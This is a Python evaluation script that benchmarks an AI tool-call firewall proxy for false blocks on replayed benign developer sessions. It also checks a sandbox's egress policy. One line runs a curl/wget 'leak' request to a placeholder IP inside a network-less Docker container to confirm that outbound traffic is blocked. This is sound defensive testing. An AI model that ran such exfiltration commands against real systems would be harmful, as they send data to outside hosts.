#!/usr/bin/env python3
"""Evaluate Live Go Plane A + Plane B on the 30 clean external developer sessions (10,658 turns)."""

from __future__ import annotations

import argparse
import json
import math
import os
import random
import subprocess
import sys
import time
import urllib.error
import urllib.request

SEED = 42
os.environ["PYTHONHASHSEED"] = str(SEED)
os.environ["NO_PROXY"] = "127.0.0.1,localhost"
os.environ["no_proxy"] = "127.0.0.1,localhost"
random.seed(SEED)

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

SRC_JSON = os.path.join(ROOT, "dataset_pipeline", "data", "processed", "dev_30_sessions.json")
OUT_JSON = os.path.join(ROOT, "bench", "dev_30_sessions_plane_ab_results.json")
CAND_DIR = os.path.join(ROOT, "ml_engine", "artifacts", "cascade")
LAYA_DIR = os.path.join(ROOT, "ml_engine", "artifacts", "laya")
GO_BIN = os.path.join(ROOT, "proxy", "bin", "talos-e2e-server.exe" if os.name == "nt" else "talos-e2e-server")
ADMIN_KEY = "talos-ext-admin"


def _cp_upper_95(k: int, n: int) -> float:
    from scipy.stats import beta

    return 100.0 if k >= n else float(100.0 * beta.ppf(0.95, k + 1, n - k))


def _http_json(url: str, payload: dict | None = None, headers: dict | None = None, timeout: float = 30.0) -> tuple[int, dict]:
    hdrs = {"Content-Type": "application/json", "Connection": "close"}
    if headers:
        hdrs.update(headers)
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(url, data=data, headers=hdrs, method="POST" if data is not None else "GET")
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        raw = resp.read().decode("utf-8", errors="replace")
        return resp.status, json.loads(raw) if raw.strip() else {}


def _wait_health(url: str, proc: subprocess.Popen, deadline_sec: float = 120.0):
    t0 = time.time()
    while time.time() - t0 < deadline_sec:
        if proc.poll() is not None:
            raise RuntimeError(f"Service exited early with code {proc.returncode}")
        try:
            with urllib.request.urlopen(url, timeout=2.0) as r:
                if r.status == 200:
                    return
        except Exception:
            time.sleep(0.5)
    raise TimeoutError(f"Timed out waiting for {url}")


def start_stack(ml_port: int = 18180, go_port: int = 18188):
    os.makedirs(os.path.dirname(GO_BIN), exist_ok=True)
    subprocess.run(["go", "build", "-o", GO_BIN, "./cmd/server"], cwd=os.path.join(ROOT, "proxy"), check=True)
    env = os.environ.copy()
    env.update({
        "CUDA_VISIBLE_DEVICES": "",
        "HF_HUB_OFFLINE": "1",
        "TRANSFORMERS_OFFLINE": "1",
        "NO_PROXY": "127.0.0.1,localhost",
        "no_proxy": "127.0.0.1,localhost",
        "TALOS_ALTA_S_DEVICE": "cpu",
        "TALOS_POLICY_GO": "1",
        "TALOS_SESSION_RULES": "1",
        "TALOS_INVARIANTS": "1",
        "TALOS_SESSION_LEVERS": "neural",
        "TALOS_ALTA_S_CONTENT": "1",
        "TALOS_ALTA_EVIDENCE": "1",
        "TALOS_EWMA_BAR": "0.8",
        "TIER2_ONNX_OVERRIDE": os.path.join(CAND_DIR, "tier2_cnn.onnx"),
        "TIER2_VOCAB_OVERRIDE": os.path.join(CAND_DIR, "tier2_vocab.json"),
        "TIER3_MINILM_ONNX_OVERRIDE": os.path.join(CAND_DIR, "tier3_minilm_int8.onnx"),
        "TIER3_MINILM_DIR_OVERRIDE": os.path.join(CAND_DIR, "tier3_minilm_transformer"),
        "ALTA_S_CKPT": os.path.join(LAYA_DIR, "sens_int8"),
        "TALOS_ALTA_S_PATH_CKPT": os.path.join(LAYA_DIR, "path_int8"),
        "ML_SERVICE_HOST": "127.0.0.1",
        "ML_SERVICE_PORT": str(ml_port),
        "PORT": str(go_port),
        "ML_SIDECAR_URL": f"http://127.0.0.1:{ml_port}",
        "FIREWALL_MODE": "enforce",
        "ML_FALLBACK_BEHAVIOR": "fail_closed",
        "ENFORCE_TENANT_KEYS": "false",
        "ADMIN_API_KEY": ADMIN_KEY,
    })
    ml_log = open(os.path.join(ROOT, "bench", "_ext30_ml.log"), "w", encoding="utf-8")
    go_log = open(os.path.join(ROOT, "bench", "_ext30_go.log"), "w", encoding="utf-8")
    ml_proc = subprocess.Popen(
        [sys.executable, "-m", "uvicorn", "ml_service.src.main:app", "--host", "127.0.0.1", "--port", str(ml_port), "--log-level", "warning"],
        cwd=ROOT, env=env, stdout=ml_log, stderr=subprocess.STDOUT,
    )
    print(f"[*] Waiting for ml_service on 127.0.0.1:{ml_port}...", flush=True)
    _wait_health(f"http://127.0.0.1:{ml_port}/healthz", ml_proc, deadline_sec=120.0)
    go_proc = subprocess.Popen([GO_BIN], cwd=os.path.join(ROOT, "proxy"), env=env, stdout=go_log, stderr=subprocess.STDOUT)
    print(f"[*] Waiting for Go server on 127.0.0.1:{go_port}...", flush=True)
    _wait_health(f"http://127.0.0.1:{go_port}/healthz", go_proc, deadline_sec=30.0)
    print("[*] Live Go + ml_service stack ready.", flush=True)
    return ml_proc, go_proc


def run_plane_b_check(sessions: list[dict], src_json: str) -> dict:
    """Evaluate Plane B (sessiongrant egress/write policy + live Docker container) on external sessions."""
    go_code = r'''
package main

import (
    "encoding/json"
    "fmt"
    "net/url"
    "os"
    "semantic-firewall-proxy/internal/sessiongrant"
)

func main() {
    type Turn struct {
        SchemaTool   string `json:"schema_tool"`
        ArgumentsStr string `json:"arguments_str"`
    }
    type Sess struct {
        ID    string `json:"id"`
        Turns []Turn `json:"turns"`
    }
    raw, err := os.ReadFile(os.Args[1])
    if err != nil { panic(err) }
    var sessions []Sess
    if err := json.Unmarshal(raw, &sessions); err != nil { panic(err) }

    g := &sessiongrant.Grant{
        Token:        "ext30-tok",
        SessionID:    "ext30-pb",
        Attested:     true,
        Destinations: []string{"pypi.org", "files.pythonhosted.org", "github.com", "api.github.com", "registry.npmjs.org", "localhost"},
        Tainted:      true,
        LocalIngress: []string{"README.md"},
    }

    egressChecked, egressDenied := 0, 0
    writeChecked, writeHeld := 0, 0
    for _, s := range sessions {
        for _, t := range s.Turns {
            if t.SchemaTool == "http_request" {
                var a struct{ URL string `json:"url"` }
                _ = json.Unmarshal([]byte(t.ArgumentsStr), &a)
                if a.URL != "" {
                    u, perr := url.Parse(a.URL)
                    if perr == nil && u.Hostname() != "" {
                        port := "443"
                        if u.Scheme == "http" { port = "80" }
                        if p := u.Port(); p != "" { port = p }
                        egressChecked++
                        if ok, _ := sessiongrant.DecideRequest(g, sessiongrant.Request{Host: u.Hostname(), Port: port, Method: "GET"}); !ok {
                            egressDenied++
                        }
                    }
                }
            } else if t.SchemaTool == "write_file" {
                var a struct{ Filepath, Content string }
                _ = json.Unmarshal([]byte(t.ArgumentsStr), &a)
                if a.Filepath != "" {
                    writeChecked++
                    if ok, _ := sessiongrant.WriteNeedsApprovalContent(g, a.Filepath, a.Content); !ok {
                        writeHeld++
                    }
                }
            }
        }
    }

    out := map[string]any{
        "egress_checked": egressChecked,
        "egress_denied_or_held": egressDenied,
        "write_checked": writeChecked,
        "write_held": writeHeld,
    }
    b, _ := json.MarshalIndent(out, "", "  ")
    fmt.Println(string(b))
}
'''
    pb_dir = os.path.join(ROOT, "proxy", "cmd", "_ext30_pb_tmp")
    os.makedirs(pb_dir, exist_ok=True)
    pb_file = os.path.join(pb_dir, "main.go")
    try:
        with open(pb_file, "w", encoding="utf-8") as fh:
            fh.write(go_code)
        p = subprocess.run(
            ["go", "run", "./cmd/_ext30_pb_tmp", os.path.abspath(src_json)],
            cwd=os.path.join(ROOT, "proxy"),
            capture_output=True, text=True, check=True,
        )
        pb = json.loads(p.stdout)
    finally:
        import shutil
        shutil.rmtree(pb_dir, ignore_errors=True)

    base_docker = ["docker", "run", "--rm", "--cap-drop", "ALL", "--security-opt", "no-new-privileges", "--read-only", "--network", "none", "talos/tools:dev"]
    ctrl = subprocess.run(base_docker + ["sh", "-c", "echo ext30-ctrl-ok"], capture_output=True, text=True, timeout=20)
    blk = subprocess.run(base_docker + ["sh", "-c", "curl -s -m 2 http://198.51.100.77/leak || wget -qO- -T 2 http://198.51.100.77/leak"], capture_output=True, text=True, timeout=20)
    pb["docker_ctrl_exit"] = ctrl.returncode
    pb["docker_ctrl_ok"] = (ctrl.returncode == 0 and "ext30-ctrl-ok" in ctrl.stdout)
    pb["docker_strict_net_blocked"] = (blk.returncode != 0)
    return pb


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--input", default=SRC_JSON)
    ap.add_argument("--name", default="dev_30_sessions")
    ap.add_argument("--out", default=OUT_JSON)
    args = ap.parse_args()

    sessions = json.load(open(args.input, encoding="utf-8"))
    total_turns = sum(len(s["turns"]) for s in sessions)
    print(f"[*] Loaded {len(sessions)} {args.name} sessions ({total_turns} turns).", flush=True)

    pb = run_plane_b_check(sessions, args.input)
    print(f"[*] Plane B check: {pb}", flush=True)

    ml_proc, go_proc = start_stack()
    go_url = "http://127.0.0.1:18188/api/simulate"
    hdrs = {"Authorization": f"Bearer {ADMIN_KEY}"}

    t0 = time.time()
    latencies = []
    probs = []
    tier_counts = {}
    trace_model_counts = {}
    benign_blocked = 0
    benign_held = 0
    block_tiers = {}
    block_tools = {}
    blocked_examples = []
    per_session = []
    done_turns = 0

    try:
        for si, s in enumerate(sessions, 1):
            sid = s["id"]
            s_blk = 0
            s_hld = 0
            s_tiers = {}
            for t in s["turns"]:
                payload = {
                    "session_id": f"{args.name}_{sid}",
                    "tool_name": t["schema_tool"],
                    "arguments": t["arguments_str"],
                    "user_goal": t.get("goal") or s.get("user_prompt") or "Work on this software project.",
                }
                ts = time.time()
                _, resp = _http_json(go_url, payload, headers=hdrs, timeout=30.0)
                latencies.append((time.time() - ts) * 1000.0)
                probs.append(float(resp.get("probability") or 0.0))
                dec = str(resp.get("decision", "ALLOW")).upper()
                tier = str(resp.get("resolved_tier") or resp.get("tier") or "Unknown")
                tier_counts[tier] = tier_counts.get(tier, 0) + 1
                for tr_item in (resp.get("trace") or []):
                    if isinstance(tr_item, dict):
                        mname = str(tr_item.get("model") or tr_item.get("tier") or "unknown")
                        trace_model_counts[mname] = trace_model_counts.get(mname, 0) + 1
                if dec == "BLOCK":
                    benign_blocked += 1
                    s_blk += 1
                    block_tiers[tier] = block_tiers.get(tier, 0) + 1
                    block_tools[t["schema_tool"]] = block_tools.get(t["schema_tool"], 0) + 1
                    s_tiers[tier] = s_tiers.get(tier, 0) + 1
                    if len(blocked_examples) < 15:
                        blocked_examples.append({
                            "session": sid,
                            "tool": t["schema_tool"],
                            "tier": tier,
                            "reason": resp.get("reason", ""),
                            "args": t["arguments_str"][:260],
                        })
                elif dec == "HOLD":
                    benign_held += 1
                    s_hld += 1
                done_turns += 1
            per_session.append({
                "id": sid,
                "turns": len(s["turns"]),
                "benign_blocks": s_blk,
                "benign_held": s_hld,
                "turn_fpr_pct": round(100.0 * s_blk / max(len(s["turns"]), 1), 3),
                "tiers": s_tiers,
            })
            el = time.time() - t0
            eta = (total_turns - done_turns) * (el / max(done_turns, 1))
            print(f"  [{si:2d}/{len(sessions)}] {sid:<18} turns={len(s['turns']):4d} blk={s_blk:3d} hold={s_hld:3d} ({100*done_turns/total_turns:5.1f}% elapsed={el:5.0f}s eta={eta:4.0f}s)", flush=True)
    finally:
        for p in (go_proc, ml_proc):
            if p is not None and p.poll() is None:
                p.terminate()
                try:
                    p.wait(timeout=5)
                except Exception:
                    p.kill()

    lat_s = sorted(latencies)
    p50 = lat_s[len(lat_s) // 2] if lat_s else 0.0
    p95 = lat_s[int(0.95 * (len(lat_s) - 1))] if lat_s else 0.0
    prob_s = sorted(probs)
    prob_p50 = prob_s[len(prob_s) // 2] if prob_s else 0.0
    prob_p95 = prob_s[int(0.95 * (len(prob_s) - 1))] if prob_s else 0.0
    prob_max = prob_s[-1] if prob_s else 0.0
    res = {
        "corpus": args.name,
        "sessions": len(sessions),
        "turns": total_turns,
        "benign_blocked": benign_blocked,
        "benign_held": benign_held,
        "benign_gated": benign_blocked + benign_held,
        "turn_block_fpr_pct": round(100.0 * benign_blocked / total_turns, 3),
        "cp95_upper_pct": round(_cp_upper_95(benign_blocked, total_turns), 3),
        "turn_gated_fpr_pct": round(100.0 * (benign_blocked + benign_held) / total_turns, 3),
        "latency_p50_ms": round(p50, 2),
        "latency_p95_ms": round(p95, 2),
        "prob_p50": round(prob_p50, 4),
        "prob_p95": round(prob_p95, 4),
        "prob_max": round(prob_max, 4),
        "resolved_tier_counts": tier_counts,
        "trace_model_counts": trace_model_counts,
        "block_tiers": block_tiers,
        "block_tools": block_tools,
        "blocked_examples": blocked_examples,
        "plane_b": pb,
        "per_session": per_session,
        "elapsed_sec": round(time.time() - t0, 1),
    }
    with open(args.out, "w", encoding="utf-8") as fh:
        json.dump(res, fh, indent=2)
    print("\n" + json.dumps({k: v for k, v in res.items() if k != "per_session"}, indent=2), flush=True)


if __name__ == "__main__":
    main()
